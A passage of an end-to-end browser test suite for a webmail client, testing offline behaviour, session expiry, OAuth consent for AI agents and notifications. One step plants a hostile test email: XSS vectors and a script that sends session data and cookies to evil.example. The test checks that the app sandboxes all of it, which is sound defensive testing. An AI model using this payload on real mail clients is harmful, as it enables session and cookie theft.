  await until(async () => (await noted()) === 0, 'it is still noted');

  // Found by the next page only the day after: what the server has meanwhile counts, unless it is older.
  const { id, data } = (await all()).find((d) => d.data.subject === name);
  const person = await page.evaluate(() => fetch('/api/session').then((r) => r.json()).then((s) => s.user.id));
  const later = async (args, hours) => {
    await page.goto(`${url}/privacy`);
    await page.evaluate(([name, saving]) => localStorage.setItem(name, saving), [`envelope-saving-${person}:k${hours}`, JSON.stringify({ key: `k${hours}`, args, at: Date.now() - hours * 3600_000 })]);
    await page.goto(url);
    await until(async () => (await noted()) === 0, 'it is still noted');
    await row(4).waitFor();
    await quiet();
    await page.waitForTimeout(700);
  };
  await later({ id, data: { ...data, html: '<p>Older than the last words</p>' }, upload: false }, 24);
  same((await texts()).map((x) => x.includes('to the last word')), [true], 'what was written since');
  await later({ id: 987654, data: { ...data, html: '<p>Sent long ago</p>' }, upload: false }, 25);
  same((await texts()).length, 1, 'a draft that was sent since came back');
  await later({ id, data: { ...data, html: '<p>Newer than what the server has</p>' }, upload: false }, -1);
  same((await texts()).map((x) => x.includes('Newer than')), [true], 'what the server does not have');
  await post('call', { command: 'delete_draft', args: { id } });
});

await step('a file goes to the server and comes back as an attachment', async () => {
  await page.locator('body').press('c');
  await page.locator('.composer').waitFor();
  const [chooser] = await Promise.all([page.waitForEvent('filechooser'), page.locator('.composer').getByRole('button', { name: /attach/i }).first().click()]);
  await chooser.setFiles({ name: 'plan.txt', mimeType: 'text/plain', buffer: Buffer.from('hello') });
  await page.locator('.composer', { hasText: 'plan.txt' }).waitFor();
  truth((await state()).requests.some((r) => r.path === '/api/files' && r.query.includes('plan.txt')), 'the file was not sent');
  await page.locator('.composer').getByRole('button', { name: /discard/i }).first().click();
});

// ----- without a network -------------------------------------------------------------------------------

await step('without a network: reading goes on, changes wait, and arrive once', async () => {
  expected = /ERR_INTERNET_DISCONNECTED|ERR_FAILED|Failed to load/;
  await row(4).waitFor();
  await quiet();
  await context.setOffline(true);
  await row(2).click();
  await page.locator('.reader iframe').first().waitFor();
  await post('forget-requests');
  const gone = await subject();
  await page.locator('body').press('e');
  // With that it was read, perhaps for the first time.
  await page.getByText(/changes? (is|are) saved when you’re back online/).waitFor({ timeout: 8000 });
  await picture(page, 'offline');
  truth(!(await list()).includes(gone), 'it is still in the list');
  same((await commands()).filter((c) => /archive|move/.test(c)), [], 'the server heard of it offline');
  // A list that is not here is not an empty one; it comes by itself.
  await page.getByPlaceholder('Search mail').fill('Cappadocia');
  await page.getByText('Not available offline').waitFor();
  same(await page.locator('.toast').allInnerTexts().then((all) => all.filter((x) => /connection|reached/.test(x))), [], 'said in toasts, too');
  await context.setOffline(false);
  await until(async () => (await commands()).filter((c) => /archive|move/.test(c)).length === 1, 'the change did not arrive', 15000);
  await page.waitForTimeout(600);
  same((await commands()).filter((c) => /archive|move/.test(c)).length, 1, 'times it arrived');
  await until(async () => !(await page.locator('.offline-notice').count()), 'the notice stayed');
  await page.locator('.list .row', { hasText: 'Cappadocia' }).first().waitFor();
  await page.getByPlaceholder('Search mail').fill('');
  await row(4).waitFor();
  truth(!(await list()).includes(gone), 'it came back into the list');
});

await step('done without a network, and the first answer is a no: only one of ours counts, and no words are lost', async () => {
  expected = /ERR_INTERNET_DISCONNECTED|ERR_FAILED|Failed to load|40[03]/;
  await context.setOffline(true);
  await row(2).click();
  await page.locator('.reader iframe').first().waitFor();
  await post('forget-requests');
  await page.locator('body').press('e');
  await page.getByText(/changes? (is|are) saved when you’re back online/).waitFor({ timeout: 8000 });
  await page.locator('body').press('c');
  await page.locator('.composer .subject input').fill('Refused');
  await editor().fill('A long letter nobody wants to write twice');
  await page.locator('.composer').getByRole('button', { name: 'Close (Esc)' }).click();
  // Somebody's proxy first; then the draft is refused for good.
  await post('state', { refuse: { command: '(archive|move)_.*', status: 403, times: 1 } });
  await context.setOffline(false);
  await until(async () => (await count(/^(archive|move)_/)) === 0 && !(await state()).refuse, 'it was not asked', 15_000);
  await post('state', { refuse: { command: 'save_draft', status: 400, times: 1, body: { kind: 'invalid', message: 'That file is gone.' } } });
  await until(async () => (await count(/^(archive|move)_/)) === 1, 'the change is lost', 15_000);
  await page.locator('.toast', { hasText: 'That file is gone.' }).waitFor();
  await until(async () => (await editor().innerText().catch(() => '')).includes('A long letter'), 'the letter is lost');
  await page.locator('.composer').getByRole('button', { name: /discard/i }).first().click();
});

await step('without a network the page opens again, with the mail and what waits', async () => {
  expected = /ERR_INTERNET_DISCONNECTED|ERR_FAILED|Failed to load/;
  await page.evaluate(() => navigator.serviceWorker.ready.then(() => true));
  await page.reload();
  await row(4).waitFor();
  await quiet();
  await page.waitForTimeout(1200);
  await context.setOffline(true);
  const gone = await (async () => {
    await row(3).click();
    await page.locator('.reader iframe').first().waitFor();
    const s = await subject();
    await page.locator('body').press('e');
    return s;
  })();
  await page.waitForTimeout(1200);
  await page.reload();
  await row(4).waitFor({ timeout: 10000 });
  truth(!(await list()).includes(gone), 'the change is forgotten after loading again');
  await post('forget-requests');
  await context.setOffline(false);
  await until(async () => (await commands()).filter((c) => /archive|move/.test(c)).length === 1, 'the change did not arrive', 15000);
});

await step('the server starts anew: everything is asked again, and events go on', async () => {
  expected = /ERR_|Failed to load|502/;
  await post('restart');
  await until(async () => (await state()).streams > 0, 'no stream came back', 15000);
  await page.waitForTimeout(500);
  const { ok } = await post('call', { command: 'threads', args: { query: { mailbox: { kind: 'unified', role: 'inbox' }, filter: { category: 'people' }, search: null, offset: 0, limit: 5 } } });
  await post('call', { command: 'move_threads', args: { threadIds: [ok.items[1].id], toRole: 'archive', toFolderId: null, target: { kind: 'role', role: 'archive' } } });
  await until(async () => !(await list()).includes(ok.items[1].subject), 'the change does not show');
});

// ----- two tabs ----------------------------------------------------------------------------------------------
group = 5;

await step('a server that takes its time: what is kept here shows at once, and a new device is told what it waits for', async () => {
  await quiet();
  await page.waitForTimeout(400);
  await post('state', { delay: 5000 });
  const start = Date.now();
  await page.reload();
  await row(4).waitFor({ timeout: 4500 });
  truth(Date.now() - start < 4000, `it took ${Date.now() - start} ms`);
  const { page: p, context } = await person();
  await post('state', { delay: 0 });
  await p.goto(url);
  await p.evaluate(() => fetch('/stand-in/enter', { method: 'POST' }));
  await post('state', { delay: 2500 });
  await p.goto(url);
  await p.getByRole('status').filter({ hasText: 'Opening your mailbox…' }).waitFor();
  await picture(p, 'opening');
  await row(4, p).waitFor({ timeout: 30_000 });
  same(await p.getByText('Opening your mailbox…').count(), 0, 'it still says so');
  await post('state', { delay: 0 });
  await context.close();
});

await step('two tabs: what one does the other shows, settings too', async () => {
  const other = watch(await context.newPage());
  await other.goto(url);
  await row(4, other).waitFor();
  await page.bringToFront();
  const gone = await about(1);
  truth((await list(other)).includes(gone), 'the tabs show different lists');
  await row(1).click();
  await page.locator('body').press('e');
  await other.bringToFront();
  await until(async () => !(await list(other)).includes(gone), `"${gone}" is still in the other tab`);
  await page.bringToFront();
  await page.keyboard.press('Control+,');
  await page.locator('.window nav button', { hasText: 'Appearance' }).click();
  await button('Dark').click();
  await until(async () => (await other.evaluate(() => document.documentElement.dataset.theme)) === 'dark', 'the other tab stayed light');
  await button('Light').click();
  await page.keyboard.press('Escape');
  await other.close();
});

await step('a conversation in a window of its own', async () => {
  await row(0).click();
  await page.locator('.reader iframe').first().waitFor();
  const [win] = await Promise.all([context.waitForEvent('page'), row(0).dblclick()]);
  watch(win);
  await win.locator('.reader .subject-block h2').waitFor({ timeout: 10000 });
  same(await subject(win), await subject(), 'its subject');
  await win.close();
});

// ----- hostile mail ------------------------------------------------------------------------------------------------

await step('hostile mail reaches neither the page, the session nor the API', async () => {
  expected = /Blocked|Refused|violates|sandbox|Content Security Policy|ERR_/i;
  await context.route('https://evil.example/**', (r) => r.abort());
  const { ok } = await post('call', { command: 'threads', args: { query: { mailbox: { kind: 'unified', role: 'inbox' }, filter: { category: 'people' }, search: null, offset: 0, limit: 5 } } });
  const { ok: detail } = await post('call', { command: 'thread', args: { id: ok.items[0].id } });
  const message = detail.messages.at(-1);
  const leaks = [];
  page.on('request', (r) => r.url().includes('evil.example') && leaks.push(r.url()));
  const attack = "try{top.pwned=1}catch(e){};try{parent.pwned=1}catch(e){};fetch('/api/session').then(r=>r.text()).then(t=>{new Image().src='https://evil.example/'+encodeURIComponent(t+document.cookie)})";
  await post('mail', {
    id: message.id,
    html: `<html><head><base href="https://evil.example/"><meta http-equiv="refresh" content="1;url=https://evil.example/refresh"><script>${attack}</script></head>
      <body onload="${attack}"><p id="hostile">You have won.</p>
      <img src="x" onerror="${attack}"><img src="/api/session/sign-out"><img src="/api/attachments/1">
      <svg onload="${attack}"><script>${attack}</script><a xlink:href="javascript:${attack}"><text>svg</text></a></svg>
      <iframe src="/api/session"></iframe><iframe srcdoc="<script>${attack}</script>"></iframe><object data="/api/session"></object><embed src="/api/session">
      <link rel="stylesheet" href="/api/files/x"><style>@import url(/api/session); body { background: url(/api/devices) }</style>
      <form id="f" action="/api/session/sign-out" method="post"><button id="press">Claim</button><input name="q" type="password"></form>
      <a id="js" href="javascript:${attack}">claim here</a> <a id="own" href="${url}/api/session">ours</a> <a id="ok" href="https://evil.example/page">theirs</a>
      <template><img src=x onerror="${attack}"></template><math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=${attack}&gt;"></table></math></body></html>`,
  });
  await page.locator('.list .row', { hasText: ok.items[0].subject }).first().click();
  const frame = page.frameLocator('.reader iframe').last();
  await frame.locator('#hostile, p', { hasText: 'You have won.' }).first().waitFor();
  await post('forget-requests');
  for (const id of ['#press', '#js', '#own']) if (await frame.locator(id).count()) await frame.locator(id).first().click({ timeout: 1500 }).catch(() => {});
  await page.waitForTimeout(1800);
  same(await page.evaluate(() => window.pwned ?? null), null, 'a script of the mail ran');
  same(leaks.filter((u) => !u.endsWith('/page')), [], 'addresses it reached');
  same(new URL(page.url()).origin, url, 'where the page is');
  same(await page.evaluate(() => document.cookie), '', 'the cookie, read by a script');
  same(await page.evaluate(() => fetch('/api/session').then((r) => r.status)), 200, 'the session');
  const { requests } = await state();
  same(requests.filter((r) => /sign-out|devices|attachments\/1$/.test(r.path)), [], 'requests of ours it made');
  const sandbox = await page.locator('.reader iframe').last().getAttribute('sandbox');
  truth(!/allow-scripts/.test(sandbox) || !/allow-same-origin/.test(sandbox), `the frame may run scripts with our origin: ${sandbox}`);
  await context.unroute('https://evil.example/**');
});

// ----- the session ends --------------------------------------------------------------------------------------------------

await step('the session ends while a message is written: it is there after signing in again', async () => {
  expected = /401/;
  await page.locator('body').press('c');
  await page.locator('.composer').waitFor();
  await editor().fill('Not to be lost');
  await post('expire');
  await editor().press('End');
  await page.keyboard.type(' at all');
  await page.getByRole('heading', { name: 'Sign in again' }).waitFor({ timeout: 8000 });
  await picture(page, 'again');
  await button('Sign in with a passkey').click();
  await page.locator('.sign-in-again').waitFor({ state: 'detached' });
  truth((await page.locator('.composer').innerText()).includes('Not to be lost at all'), 'the text is gone');
  await until(async () => (await commands()).includes('save_draft'), 'it is not saved after signing in again', 8000);
  await page.locator('.composer').getByRole('button', { name: /discard/i }).first().click();
});

/** From Settings to the page of a provider's mailbox. */
async function addMailbox(p) {
  await p.goto(`${url}/?open=account`);
  await p.locator('.window nav button', { hasText: 'Accounts' }).first().click();
  await p.getByRole('dialog').getByRole('button', { name: 'Add account' }).click();
  await p.locator('.prov', { hasText: 'Google' }).click();
}

await step('pop-ups are blocked: this tab goes to the provider, and comes back with the mailbox', async () => {
  await addMailbox(page);
  await page.evaluate(() => (window.open = () => null));
  await button('Continue').click();
  await page.getByRole('link', { name: 'Allow' }).click();
  await page.getByRole('heading', { name: 'You’re all set' }).waitFor();
  same(await page.evaluate(() => Object.keys(sessionStorage).filter((k) => /connect/.test(k))), [], 'what the tab kept of it');
  await button(/Open Envelope/).click();
  await page.reload();
  await row(4).waitFor();
  same(await page.getByRole('heading', { name: 'You’re all set' }).count(), 0, 'told twice');
});

await step('under a finger it is this tab, too; saying no there is no error', async () => {
  const { page: p, context } = await person({ viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true });
  await p.goto(url);
  await p.evaluate(() => fetch('/stand-in/enter', { method: 'POST', body: '{"mail":false}' }));
  await p.goto(url);
  await button(/Get started/, p).click();
  await p.locator('.prov', { hasText: 'Google' }).click();
  await button('Continue', p).click();
  await p.getByRole('link', { name: 'Cancel' }).click();
  await p.getByText('You sign in on Google’s own page').waitFor();
  same(await p.locator('.error').count(), 0, 'errors about it');
  await button('Continue', p).click();
  await p.getByRole('link', { name: 'Allow' }).click();
  await p.getByRole('heading', { name: 'You’re all set' }).waitFor();
  await context.close();
});

await step('a shared mailbox: Microsoft is asked once, in a window or in this tab, and what is wrong with it is said', async () => {
  await post('microsoft');
  await page.goto(`${url}/?open=account`);
  await page.locator('.window nav button', { hasText: 'Accounts' }).first().click();
  await page.getByRole('dialog').getByRole('button', { name: 'Add account' }).click();
  await page.locator('.prov', { hasText: 'Shared mailbox' }).click();
  await page.getByLabel('Address of the shared mailbox').fill('closed@lumen.example');
  await page.getByLabel('Name that recipients see').fill('Lumen Info');
  await page.keyboard.press('Enter');
  await page.locator('.note', { hasText: 'Microsoft asks you once' }).waitFor();
  await picture(page, 'shared-mailbox');
  // Saying no is no error, and it can be asked again.
  const go = button('Continue at Microsoft');
  const [popup] = await Promise.all([page.waitForEvent('popup'), go.click()]);
  await Promise.all([popup.waitForEvent('close'), popup.getByRole('link', { name: 'Cancel' }).click()]);
  await go.waitFor();
  same(await page.locator('.card .error').count(), 0, 'errors about it');
  await page.evaluate(() => (window.open = () => null));
  await go.click();
  await page.getByRole('link', { name: 'Allow' }).click();
  // Back here with an answer: everything is as it was typed, and says what somebody else has to do.
  await page.locator('.card .error', { hasText: 'may not open closed@lumen.example' }).waitFor();
  same([await page.locator('#sh-email').inputValue(), await page.locator('#sh-name').inputValue()], ['closed@lumen.example', 'Lumen Info'], 'what the form has');
  await page.locator('#sh-email').fill('info@lumen.example');
  await button('Add account').last().click();
  await page.getByRole('heading', { name: 'You’re all set' }).waitFor();
  await button(/Open Envelope/).click();
  await page.goto(`${url}/?open=account`);
  await page.locator('.window nav button', { hasText: 'Accounts' }).first().click();
  await page.locator('.acct', { hasText: 'info@lumen.example' }).getByText(/ · Shared mailbox · opens with /).waitFor();
  await page.keyboard.press('Escape');
});

group = 6;
await step('the word of the other window is lost: coming back here finds out', async () => {
  await post('no-mail');
  await post('state', { mute: true });
  await page.goto(url);
  await button(/Get started/).click();
  await page.locator('.prov', { hasText: 'Google' }).click();
  const [popup] = await Promise.all([page.waitForEvent('popup'), button('Continue').click()]);
  await popup.getByRole('link', { name: 'Allow' }).click();
  await popup.waitForEvent('close');
  await page.bringToFront();
  await page.evaluate(() => window.dispatchEvent(new Event('focus')));
  await page.getByRole('heading', { name: 'You’re all set' }).waitFor();
  await post('state', { mute: false });
  await button(/Open Envelope/).click();
  await row(4).waitFor();
});

await step('Google becomes one more way to sign in', async () => {
  await page.goto(`${url}/?open=account`);
  const [popup] = await Promise.all([page.waitForEvent('popup'), button('Add Google').click()]);
  await popup.getByRole('link', { name: 'Allow' }).waitFor();
  await page.waitForTimeout(3500);
  await button('Waiting for Google…').waitFor();
  await Promise.all([popup.waitForEvent('close'), popup.getByRole('link', { name: 'Allow' }).click()]);
  await page.locator('.cloud-section .row', { hasText: 'alex@gmail.example' }).waitFor();
  await page.keyboard.press('Escape');
});

/** Something is written, and the session ends; returns what was written until the page to sign in came. */
async function endWriting(words) {
  await page.locator('body').press('c');
  await page.locator('.composer .subject input').fill(words);
  await editor().fill('Not to be lost');
  await post('expire');
  await editor().press('End');
  await page.keyboard.type(' at all');
  await page.getByRole('heading', { name: 'Sign in again' }).waitFor({ timeout: 8000 });
  // It stands behind the page to sign in, where nothing is drawn.
  const written = (await editor().textContent()).trim();
  truth(written.startsWith('Not to be lost'), `written: ${written}`);
  return written;
}

await step('signed in again at Google, in a window: what was being written is still open', async () => {
  expected = /401/;
  const written = await endWriting('Kept open');
  const [popup] = await Promise.all([page.waitForEvent('popup'), button('Sign in with Google').click()]);
  await popup.getByRole('link', { name: 'Allow' }).waitFor();
  await page.waitForTimeout(3500);
  await page.getByText('Waiting for Google…').waitFor();
  await picture(page, 'again-waiting');
  await Promise.all([popup.waitForEvent('close'), popup.getByRole('link', { name: 'Allow' }).click()]);
  await page.locator('.sign-in-again').waitFor({ state: 'detached' });
  truth((await page.locator('.composer').innerText()).includes(written), 'the text is gone');
  await page.locator('.composer').getByRole('button', { name: /discard/i }).first().click();
});

await step('signed in again at Google in this tab: it is among the drafts', async () => {
  expected = /401/;
  const written = await endWriting('Kept as a draft');
  await page.evaluate(() => (window.open = () => null));
  await button('Sign in with Google').click();
  await page.getByRole('link', { name: 'Allow' }).click();
  await row(4).waitFor();
  await page.locator('.sidebar button', { hasText: 'Drafts' }).first().click();
  const draft = page.locator('.list .row', { hasText: 'Kept as a draft' });
  await draft.waitFor();
  await until(async () => (await commands()).includes('save_draft'), 'the server does not have it', 8000);
  await draft.click();
  await until(async () => (await page.locator('.composer').allInnerTexts()).join().includes(written), `"${written}" is gone`);
  await page.locator('.sidebar button', { hasText: 'Inbox' }).first().click();
});

// ----- agents ---------------------------------------------------------------------------------------------------------------

const ask = (over = {}) => {
  const q = { response_type: 'code', client_id: 'https://claude.example/client', redirect_uri: 'https://claude.example/callback', scope: 'mail.read mail.modify mail.send calendar.read', state: 's1', code_challenge: 'x'.repeat(43), code_challenge_method: 'S256', ...over };
  return `${url}/oauth/authorize?${new URLSearchParams(q)}`;
};

await step('an agent asks: who, where to, and nothing allowed in a hurry or by default', async () => {
  const p = watch(await context.newPage());
  await p.goto(ask());
  await p.getByRole('heading', { name: 'Give “Claude” access?' }).waitFor();
  truth((await p.locator('.who').innerText()).includes('claude.example'), 'the address is not shown');
  same(await p.evaluate(() => document.activeElement?.tagName), 'H1', 'what has the focus');
  truth(!(await p.getByRole('checkbox', { name: /^Send mail/ }).isChecked()), 'sending is on by itself');
  truth(await p.getByRole('checkbox', { name: /^Read mail/ }).isChecked(), 'reading was asked for');
  await p.getByRole('checkbox', { name: /^Send mail/ }).check();
  await p.getByRole('alert').filter({ hasText: 'hide instructions' }).waitFor();
  await picture(p, 'consent-sending');
  await button('Only read', p).click();
  await picture(p, 'consent');
  // In a small window the whole page scrolls, by the keyboard, too, down to the answer.
  for (const [width, height] of [[390, 844], [1280, 640], [320, 480]]) {
    await p.setViewportSize({ width, height });
    await p.locator('h1').focus();
    // The way down may still be going on, and end after a single press.
    await until(async () => {
      await p.keyboard.press('Home');
      return p.evaluate(() => scrollY === 0);
    }, 'the page does not go to its beginning');
    await until(async () => {
      await p.keyboard.press('End');
      return p.evaluate(() => [...document.querySelectorAll('.actions button')].every((b) => b.getBoundingClientRect().bottom <= innerHeight && b.getBoundingClientRect().top >= 0));
    }, `at ${width}x${height} the answers are out of reach`);
    same(await p.evaluate(() => document.documentElement.scrollWidth <= innerWidth), true, `it fits ${width} pixels`);
  }
  await p.setViewportSize({ width: 1440, height: 900 });
  await context.route('https://claude.example/**', (r) => r.fulfill({ body: 'back at the agent' }));
  await until(() => button('Allow', p).isEnabled(), 'Allow stays off');
  await button('Allow', p).click();
  await p.waitForURL('https://claude.example/callback**');
  const back = new URL(p.url()).searchParams;
  truth(back.get('code') && back.get('state') === 's1', `the answer: ${p.url()}`);
  same((await state()).decision, { scopes: ['mail.read', 'calendar.read'], accounts: null }, 'what it may do');
  await p.close();
});

const sure = (p = page) => p.getByRole('dialog', { name: 'Confirm that it’s you' });
/** Whoever is signed in did so a while ago. */
const longAgo = () => post('state', { stale: Date.now() });

await step('signed in a while ago: an agent is let in only after signing in once more', async () => {
  expected = /403/;
  await longAgo();
  const p = watch(await context.newPage());
  const notes = ask({ client_id: 'https://notes.example/client', redirect_uri: 'https://notes.example/callback' });
  await p.goto(notes);
  await until(() => button('Allow', p).isEnabled(), 'Allow stays off');
  await button('Allow', p).click();
  await sure(p).waitFor();
  await p.waitForTimeout(400);
  await picture(p, 'confirm');
  await sure(p).getByRole('button', { name: 'Cancel' }).click();
  await sure(p).waitFor({ state: 'detached' });
  same([await p.getByRole('alert').count(), await button('Allow', p).isEnabled()], [0, true], 'errors, and whether it can be asked again');
  await context.route('https://notes.example/**', (r) => r.fulfill({ body: 'back at the agent' }));
  await button('Allow', p).click();
  // The keys are this page's: another one of the same browser has none.
  const keys = await context.newCDPSession(p);
  await keys.send('WebAuthn.enable');
  const { authenticatorId } = await keys.send('WebAuthn.addVirtualAuthenticator', {
    options: { protocol: 'ctap2', transport: 'internal', hasResidentKey: true, hasUserVerification: true, isUserVerified: true, automaticPresenceSimulation: true },
  });
  for (const credential of (await main.keys.send('WebAuthn.getCredentials', { authenticatorId: main.authenticatorId })).credentials) await keys.send('WebAuthn.addCredential', { authenticatorId, credential });
  await sure(p).getByRole('button', { name: 'Sign in with a passkey' }).click();
  await p.waitForURL('https://notes.example/callback**');
  truth(new URL(p.url()).searchParams.get('code'), `the answer: ${p.url()}`);
  // It comes back for more. What it was given is the measure: single mailboxes do not become all of them.
  await p.goto(notes);
  await p.getByText('So far it may use: All mailboxes.').waitFor();
  await p.getByRole('radio', { name: 'Only these' }).check();
  await until(() => button('Allow', p).isEnabled(), 'Allow stays off');
  await button('Allow', p).click();
  await p.waitForURL('https://notes.example/callback**');
  await p.goto(notes);
  await p.getByText('So far it may use: alex@').waitFor();
  truth(await p.getByRole('radio', { name: 'Only these' }).isChecked(), 'all mailboxes are ticked again');
  await picture(p, 'consent-again');
  await p.close();
});

await step('an agent asks somebody who is not signed in: that comes first, then the question', async () => {
  const { page: p, context } = await person();
  await p.goto(ask());
  const google = button('Sign in with Google', p);
  await google.waitFor();
  truth(await google.evaluate((b) => b.getBoundingClientRect().bottom <= innerHeight), 'the page to sign in is out of sight');
  same(await p.locator('main').count(), 1, 'pages shown');
  same(await p.locator('.about').count(), 0, 'talk about Envelope');
  await google.click();
  await p.getByRole('link', { name: 'Allow' }).click();
  await p.getByRole('heading', { name: 'Give “Claude” access?' }).waitFor();
  await context.close();
});

await step('an agent nobody vouches for, refused', async () => {
  const p = watch(await context.newPage());
  await p.goto(ask({ client_id: 'unknown', redirect_uri: 'http://127.0.0.1:9999/cb' }));
  await p.getByText('Nobody has confirmed this name').waitFor();
  await p.getByText('A program on this computer').waitFor();
  await context.route('http://127.0.0.1:9999/**', (r) => r.fulfill({ body: 'back' }));
  await button('Don’t allow', p).click();
  await p.waitForURL('http://127.0.0.1:9999/cb**');
  same(new URL(p.url()).searchParams.get('error'), 'access_denied', 'the answer');
  await p.close();
});

await step('the page that asks shows nothing inside another page', async () => {
  expected = /frame-ancestors|X-Frame-Options|Refused/;
  const p = watch(await context.newPage());
  await context.route('https://claude.example/**', (r) => r.fulfill({ contentType: 'text/html', body: `<iframe id="f" src="${ask()}" width="800" height="600"></iframe>` }));
  await p.goto('https://claude.example/trap').catch(() => {});
  await p.waitForTimeout(1200);
  same(await p.frameLocator('#f').getByRole('button', { name: 'Allow' }).count(), 0, 'buttons in the frame');
  await p.close();
});

await step('Settings: the agent, what it did, a token shown once, and removing them', async () => {
  await page.keyboard.press('Control+,');
  await page.locator('.window nav button', { hasText: 'Agents' }).click();
  const claude = page.locator('.cloud-section .row', { hasText: 'Read mail' }).filter({ hasText: 'Claude' });
  await claude.waitFor();
  truth((await page.locator('.cloud-section').innerText()).includes(`${url}/mcp`), 'the address to connect with');
  await claude.getByRole('button', { name: 'Activity' }).click();
  await claude.getByText('Searched for "invoice"').waitFor();
  await picture(page, 'agents');
  await button('Make a token').click();
  await page.getByLabel('What it is for').fill('Backup script');
  await picture(page, 'token');
  await page.locator('.make').getByRole('button', { name: 'Make a token' }).click();
  truth(/^env_/.test(await page.locator('.token').innerText()), 'no token');
  await button('Done').click();
  same(await page.locator('.token').count(), 0, 'tokens still shown');
  await claude.getByRole('button', { name: 'Remove' }).click();
  await page.getByRole('alertdialog').getByRole('button', { name: 'Remove' }).click();
  await claude.waitFor({ state: 'detached' });
});

await step('Settings: name, passkeys, devices and notifications', async () => {
  const tab = (name) => page.locator('.window nav button', { hasText: name }).click();
  await tab('Envelope account');
  await page.locator('.cloud-section form .input').first().fill('Alex M.');
  await button('Save').click();
  await page.locator('.toast', { hasText: 'Saved' }).first().waitFor();
  await page.locator('.cloud-section .row', { hasText: 'Chrome on Linux' }).first().waitFor();
  await picture(page, 'account');
  await tab('Devices');
  await page.locator('.cloud-section .row', { hasText: 'This device' }).waitFor();
  await picture(page, 'devices');
  await tab('Notifications');
  await page.getByText('Notifications on this device').waitFor();
  await tab('General');
  await page.getByText('Open e-mail links in Envelope').waitFor();
  same(await page.getByText('Start with').count(), 0, 'settings only a desktop has');
  await page.keyboard.press('Escape');
});

group = 7;
await step('notifications: the browser is asked for nothing before a yes; on, on for the next session as well, off, and gone with signing out', async () => {
  const { page: p, context } = await person();
  // The browser's part, which the browser of a test has not: what it remembers is in a cookie, which signing out leaves alone.
  await context.addInitScript(() => {
    const kept = () => JSON.parse(decodeURIComponent(document.cookie.match(/push=([^;]*)/)?.[1] ?? '%7B%7D'));
    const keep = (more) => (document.cookie = `push=${encodeURIComponent(JSON.stringify({ ...kept(), ...more }))}; path=/`);
    const made = (endpoint) => ({ endpoint, toJSON: () => ({ endpoint, keys: { p256dh: 'p', auth: 'a' } }), unsubscribe: async () => !!keep({ endpoint: null }) });
    window.asked = 0;
    Object.defineProperty(Notification, 'permission', { get: () => kept().permission ?? 'default' });
    Notification.requestPermission = async () => (keep({ permission: kept().answer }), kept().answer);
    PushManager.prototype.getSubscription = async () => (window.asked++, kept().endpoint ? made(kept().endpoint) : null);
    PushManager.prototype.subscribe = async () => {
      if (kept().broken) throw new DOMException('Registration failed - push service error', 'AbortError');
      keep({ endpoint: `https://push.example/${Math.random()}` });
      return made(kept().endpoint);
    };
    window.pretend = keep;
    window.pretended = kept;
  });
  const enter = () => p.evaluate(() => fetch('/stand-in/enter', { method: 'POST' }).then((r) => r.json())).then((s) => s.device);
  const open = async () => {
    await p.goto(url);
    await row(4, p).waitFor();
    await p.waitForFunction(() => navigator.serviceWorker.controller);
    await p.waitForTimeout(500);
  };
  const settings = async () => {
    await p.keyboard.press('Control+,');
    await p.locator('.window nav button', { hasText: 'Notifications' }).click();
  };
  const toggle = p.getByRole('switch', { name: 'Notifications on this device' });
  const signedUp = async () => (await state()).pushes;
  const pretend = (more) => p.evaluate((more) => void window.pretend(more), more);
  const endpoint = () => p.evaluate(() => window.pretended().endpoint);
  await post('state', { pushKey: 'BKey', pushes: {} });
  await p.goto(url);
  let device = await enter();
  await open();
  await open();
  same(await p.evaluate(() => window.asked), 0, 'asked for notifications nobody wants');
  await settings();
  // Closed without an answer, then a browser that cannot.
  await pretend({ answer: 'default' });
  await toggle.click();
  await p.waitForTimeout(300);
  same([await toggle.isEnabled(), await p.locator('.toast').count()], [true, 0], 'after closing the question');
  await pretend({ answer: 'granted', broken: true });
  await toggle.click();
  await p.locator('.toast', { hasText: 'couldn’t turn on notifications' }).waitFor();
  same([await toggle.getAttribute('aria-checked'), await signedUp()], ['false', {}], 'after the browser failed');
  await pretend({ broken: false });
  await toggle.click();
  await until(async () => (await toggle.getAttribute('aria-checked')) === 'true', 'it is not on');
  const first = await endpoint();
  same(await signedUp(), { [first]: device }, 'signed up');
  // The same session: nothing to say. Another one of the same person: its notifications come here again.
  await post('forget-requests');
  await open();
  same((await state()).requests.filter((r) => r.path === '/api/push').length, 0, 'signed up again for nothing');
  await post('state', { pushes: {} });
  device = await enter();
  await open();
  await until(async () => (await signedUp())[first] === device, 'the new session has no notifications');
  await settings();
  await until(async () => (await toggle.getAttribute('aria-checked')) === 'true', 'it is not on any more');
  await toggle.click();
  await until(async () => (await toggle.getAttribute('aria-checked')) === 'false', 'it is not off');
  same([await signedUp(), await endpoint()], [{}, null], 'after switching it off');
  // No, for good: said once, and there is nothing left to press.
  const again = async (more) => {
    await pretend(more);
    await p.locator('.window nav button', { hasText: 'Devices' }).click();
    await p.locator('.window nav button', { hasText: 'Notifications' }).click();
  };
  await again({ permission: 'default', answer: 'denied' });
  await toggle.click();
  await p.locator('.toast', { hasText: 'Your browser blocks notifications' }).waitFor();
  await until(() => toggle.isDisabled(), 'it can be pressed though the browser says no');
  await again({ permission: 'granted', answer: 'granted' });
  await toggle.click();
  await until(async () => (await toggle.getAttribute('aria-checked')) === 'true', 'it is not on again');
  await p.locator('.window nav button', { hasText: 'Envelope account' }).click();
  await button('Sign out', p).click();
  await button('Sign in with a passkey', p).waitFor();
  same(await endpoint(), null, 'the browser still gets them after signing out');
  await post('state', { pushKey: null, pushes: {} });
  await context.close();
});

group = 6;
await step('signed in a while ago: a new recovery code, by Google in a window; and the code itself does', async () => {
  expected = /403/;
  await page.keyboard.press('Control+,');
  await page.locator('.window nav button', { hasText: 'Envelope account' }).click();
  const make = async () => {
    await longAgo();
    await button('Make a new code').click();
    await page.getByRole('alertdialog').getByRole('button', { name: 'Make a new code' }).click();
    await sure().waitFor();
  };
  const shown = async () => {
    await sure().waitFor({ state: 'detached' });
    const code = page.locator('.cloud-section output');
    await until(async () => (await code.count()) > 0 && (await code.innerText()) !== recovery, 'no new code');
    recovery = await code.innerText();
  };
  await make();
  const [popup] = await Promise.all([page.waitForEvent('popup'), sure().getByRole('button', { name: 'Sign in with Google' }).click()]);
  await Promise.all([popup.waitForEvent('close'), popup.getByRole('link', { name: 'Allow' }).click()]);
  await shown();
  await make();
  await sure().getByRole('button', { name: 'Use a recovery code' }).click();
  await sure().getByLabel('Recovery code').fill('AAAAA-BBBBB-CCCCC-DDDDD-EEEEE');
